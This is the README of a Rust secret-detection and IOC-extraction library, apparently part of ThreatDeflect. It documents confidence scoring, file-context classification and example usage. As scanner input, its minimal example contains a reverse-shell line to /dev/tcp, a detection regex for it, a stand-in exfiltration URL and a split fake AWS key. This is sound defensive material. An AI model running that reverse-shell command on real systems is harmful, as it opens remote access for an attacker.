# threatdeflect-core

High-performance secret detection, confidence scoring, and IOC extraction engine written in Rust.

[![Crates.io](https://img.shields.io/crates/v/threatdeflect-core.svg)](https://crates.io/crates/threatdeflect-core)
[![License: GPL-3.0](https://img.shields.io/badge/license-GPL--3.0-blue.svg)](https://github.com/DevGreick/ThreatDeflect/blob/main/LICENSE)

## What it does

`threatdeflect-core` scans source code and text files looking for:

- **Leaked secrets**: AWS keys, GitHub tokens, API keys, database connection strings, private keys, and many other credential formats
- **Suspicious behavior**: reverse shells, downloads piped into a shell, encoded payload execution, crypto miners, unsafe deserialization
- **Indicators of Compromise (IOCs)**: `http` and `https` URLs found in the code, including URLs hidden in base64, hex, percent-encoding, and char code arrays

The detection rules are not built in: you pass them as `(rule_id, regex)` pairs. The rule set used by ThreatDeflect is in [`rules.yaml`](https://github.com/DevGreick/ThreatDeflect/blob/main/threatdeflect/core/rules.yaml).

Unlike simple regex scanners, every match goes through validation and gets a **confidence score** from 0.0 to 1.0:

| Step | Effect |
|---|---|
| Format validation (token checksum, JWT structure, segment layout) | An invalid value is dropped. A verified checksum sets the confidence to 0.97 |
| Known public values (keys published in vendor documentation) | Dropped |
| Placeholders (`changeme`, `your-api-key`, `xxxx`) and variable references (`${TOKEN}`) | Dropped |
| Value assigned by context (`api_key = "..."`) | Must look random. High entropy adds 0.10 and a length of 32 or more adds 0.05 |
| Test file (`tests/`, `test_*.py`) | Confidence x0.3 |
| Example and documentation files | Confidence x0.2 |
| Template file (`.env.example`, `*.template`) | Confidence x0.15 |
| Production file | Confidence x1.0 |

Two floors keep real leaks visible outside production code: a token with a plausible vendor format is never multiplied by less than 0.5, and a token with a verified checksum by less than 0.9.

Each rule starts from a base confidence chosen by its ID (see `confidence::get_base_confidence`). A rule ID the engine does not know starts at 0.50.

## Quick start

Add the engine shipped with a ThreatDeflect release to your `Cargo.toml`, as a git dependency pinned to the release tag:

```toml
[dependencies]
threatdeflect-core = { git = "https://github.com/DevGreick/ThreatDeflect", tag = "v3.6.0" }
```

The crate is also on crates.io (`cargo add threatdeflect-core`), where the published version can be behind this repository.

### Minimal example

```rust
use threatdeflect_core::SecretAnalyzer;

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let secret_rules = vec![
        ("AWS Key".to_string(), r"\bAKIA[0-9A-Z]{16}\b".to_string()),
        ("Hardcoded Password".to_string(), r#"(?i)password\s*=\s*["'][^"'\s]{8,64}["']"#.to_string()),
    ];
    let behavior_rules = vec![
        ("Suspicious Command".to_string(), r"bash\s+-i\s+>&\s*/dev/tcp/".to_string()),
    ];
    let analyzer = SecretAnalyzer::new(secret_rules, behavior_rules)?;

    let config = concat!(
        "aws_key = \"AKIA", "Z7QM4KXV2HJD5NPR\"\n",
        "password = \"changeme123\"\n",
        "callback = \"http://files.evil-updates.net/steal\"\n",
    );
    let script = "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1\n";

    let mut result = analyzer.analyze_content(config, "src/config.py", "config.py");
    result.merge(analyzer.analyze_content(script, "scripts/deploy.sh", "deploy.sh"));

    for finding in &result.findings {
        println!(
            "[{:.0}%] {} in {}:{} ({})",
            finding.confidence * 100.0,
            finding.finding_type,
            finding.file,
            finding.line,
            finding.file_context.as_str(),
        );
    }
    for ioc in &result.iocs {
        println!("IOC: {} (from {})", ioc.ioc, ioc.source_file);
    }
    assert_eq!(result.findings.len(), 2);
    Ok(())
}
```

Output:

```text
[90%] AWS Key in src/config.py:1 (Production)
[85%] Suspicious Command in scripts/deploy.sh:1 (Production)
IOC: http://files.evil-updates.net/steal (from src/config.py)
```

The placeholder password is dropped, and the key in the example is split with `concat!` so that this file does not carry a value that looks like a real credential.

Behavior rules, the second argument of `SecretAnalyzer::new`, only run on scripts and on CI and deployment files. Secret rules run on every file.

### Scanning a directory

`list_scannable_files` walks a folder the way ThreatDeflect does: it honors `.gitignore`, skips version control folders, installed dependencies (`node_modules`, `site-packages`, virtual environments), build output, binary formats, and files above 1 MB, and it never follows symbolic links.

```rust
use std::fs;
use std::path::Path;

use threatdeflect_core::{list_scannable_files, AnalysisResult, AnalyzerError, SecretAnalyzer};

fn scan_directory(analyzer: &SecretAnalyzer, root: &Path) -> Result<AnalysisResult, AnalyzerError> {
    let mut combined = AnalysisResult::new();
    for path in list_scannable_files(root)? {
        let Ok(content) = fs::read_to_string(&path) else {
            continue;
        };
        let relative = path.strip_prefix(root).unwrap_or(&path);
        let file_name = path.file_name().and_then(|name| name.to_str()).unwrap_or("");
        combined.merge(analyzer.analyze_content(&content, &relative.to_string_lossy(), file_name));
    }
    Ok(combined)
}

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let analyzer = SecretAnalyzer::new(
        vec![("AWS Key".to_string(), r"\bAKIA[0-9A-Z]{16}\b".to_string())],
        Vec::<(String, String)>::new(),
    )?;
    let result = scan_directory(&analyzer, Path::new("."))?;
    println!("{} findings", result.findings.len());
    Ok(())
}
```

`walk_repository` takes a `WalkOptions` value (`respect_ignore_files`, `scan_generated_dirs`) and returns a `WalkReport` that also lists the oversized files and the dependency folders it skipped.

### Filtering by confidence

ThreatDeflect reports findings at 0.60 or higher, keeps the 0.30 to 0.60 band for review, and discards the rest:

```rust
use threatdeflect_core::SecretAnalyzer;

fn main() -> Result<(), threatdeflect_core::AnalyzerError> {
    let analyzer = SecretAnalyzer::new(
        vec![("AWS Key".to_string(), r"\bAKIA[0-9A-Z]{16}\b".to_string())],
        Vec::<(String, String)>::new(),
    )?;
    let line = concat!("aws_key = \"AKIA", "Z7QM4KXV2HJD5NPR\"\n");
    let mut result = analyzer.analyze_content(line, "src/config.py", "config.py");
    result.merge(analyzer.analyze_content(line, "tests/test_config.py", "test_config.py"));

    let reported = result.findings.iter().filter(|f| f.confidence >= 0.60).count();
    let review = result.findings.iter().filter(|f| (0.30..0.60).contains(&f.confidence)).count();

    assert_eq!((reported, review), (1, 1));
    Ok(())
}
```

The same key scores 0.90 in `src/config.py` and 0.45 in `tests/test_config.py`.

### Serialization with serde

`AnalysisResult`, `Finding`, `Ioc`, and `FileContext` implement `Serialize` and `Deserialize`:

```rust
use threatdeflect_core::SecretAnalyzer;

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let analyzer = SecretAnalyzer::new(
        vec![("AWS Key".to_string(), r"\bAKIA[0-9A-Z]{16}\b".to_string())],
        Vec::<(String, String)>::new(),
    )?;
    let line = concat!("aws_key = \"AKIA", "Z7QM4KXV2HJD5NPR\"\n");
    let result = analyzer.analyze_content(line, "app.py", "app.py");

    let json = serde_json::to_string_pretty(&result)?;
    assert!(json.contains("\"finding_type\": \"AWS Key\""));
    Ok(())
}
```

`match_content` holds the matched value in clear text. Mask it before showing or storing the result. The engine wipes the value from memory when a `Finding` is dropped.

### File context classification

The engine classifies each file to adjust the confidence:

```rust
use threatdeflect_core::context::classify_file_context;
use threatdeflect_core::FileContext;

assert_eq!(classify_file_context("src/config.py"), FileContext::Production);
assert_eq!(classify_file_context("tests/test_auth.py"), FileContext::Test);
assert_eq!(classify_file_context("examples/demo.rs"), FileContext::Example);
assert_eq!(classify_file_context("docs/setup.md"), FileContext::Documentation);
assert_eq!(classify_file_context("config.yaml.template"), FileContext::Template);
assert_eq!(classify_file_context(".env.example"), FileContext::Template);
```

### Entropy calculation

Use the entropy function directly for custom analysis:

```rust
use threatdeflect_core::confidence::calculate_entropy;

let high = calculate_entropy("a8f2k9x1m3n7p4q6r8s2t5u0v3w1y9z");
let low = calculate_entropy("aaaaaaaaaa");

assert!(high > 4.5);
assert_eq!(low, 0.0);
```

## Architecture

```text
threatdeflect-core/src/
  analyzer.rs     SecretAnalyzer: runs every detection pass and scores the matches
  commands.rs     Shell command parsing for the behavior rules
  confidence.rs   Shannon entropy and the base confidence of each rule
  context.rs      File context and file kind, comment tracking, URL and host checks
  error.rs        AnalyzerError
  heuristics.rs   Placeholders, randomness, suppression markers, URL credentials
  lib.rs          Public re-exports
  types.rs        Finding, Ioc, AnalysisResult, FileContext
  validators.rs   Token structure and checksum validation, known public values
  walker.rs       Directory traversal with ignore rules and size limits
```

**Detection pipeline** (per file):

```text
Input (content, path, file name)
  |
  |-- 1. Private keys              PEM blocks, also base64-encoded
  |-- 2. Secret rules              regex match, validation, confidence
  |-- 3. Behavior rules            scripts, CI and deployment files only
  |-- 4. JavaScript signals        eval, document.write, innerHTML, unescape
  |-- 5. Invisible characters      bidirectional controls, zero-width characters
  |-- 6. Obfuscated JavaScript     packers and _0x identifiers
  |-- 7. High entropy strings      entropy above 5.2
  |-- 8. Encoded content           base64, hex, percent-encoding, char code arrays
  |-- 9. URL extraction            http and https URLs become IOCs
  |
  v
AnalysisResult { findings, iocs, suppressed }
```

Lock files return an empty result. `suppressed` holds the secret findings found on a line that carries a suppression marker inside a comment (`nosec`, `gitleaks:allow`, `threatdeflect:ignore`, and similar).

## Performance

- Rules are compiled once, when the analyzer is created
- Matching uses the `regex` crate, which runs in linear time on the input
- Very long lines and minified files are matched with bounded spans
- No I/O in the analyzer: it takes `&str` content, and the caller controls file reading

## Python bindings

This crate powers the Python package [ThreatDeflect](https://github.com/DevGreick/ThreatDeflect) via [PyO3](https://pyo3.rs) + [maturin](https://maturin.rs). The Python application adds:

- GitHub and GitLab repositories read through the API, without cloning
- Reputation lookups (VirusTotal, AbuseIPDB, Shodan, URLhaus, MalwareBazaar)
- Vulnerable and malicious dependency checks
- Excel, PDF, and SARIF reports
- Optional summaries with a local AI model

## License

GPL-3.0. See [LICENSE](https://github.com/DevGreick/ThreatDeflect/blob/main/LICENSE) for details.
